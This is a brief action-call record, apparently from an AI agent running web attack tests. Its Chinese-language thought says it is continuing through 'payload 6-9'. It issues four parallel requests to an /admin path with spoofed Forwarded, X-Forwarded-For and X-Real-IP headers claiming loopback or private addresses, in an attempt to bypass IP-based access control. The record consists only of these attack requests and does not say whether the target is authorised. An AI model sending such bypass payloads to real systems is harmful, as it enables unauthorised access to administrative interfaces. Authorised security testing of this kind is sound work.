# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 继续测试payload 6-9

## Params

```json
{"@action":"tool_compose","human_readable_thought":"继续测试payload 6-9","identifier":"header_spoof_round2","next_movements":[{"id":"header_spoof_test","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"forwarded_hdr\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /admin with Forwarded: for=127.0.0.1\",\"depends_on\":[]},{\"call_id\":\"xff_chain\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /admin with X-Forwarded-For: 127.0.0.1, 192.168.1.1\",\"depends_on\":[]},{\"call_id\":\"xrealip_127002\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /admin with X-Real-IP: 127.0.0.2\",\"depends_on\":[]},{\"call_id\":\"combo_xff_xri\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /admin with X-Forwarded-For: 127.0.0.1 + X-Real-IP: 127.0.0.1\",\"depends_on\":[]}]"}
```

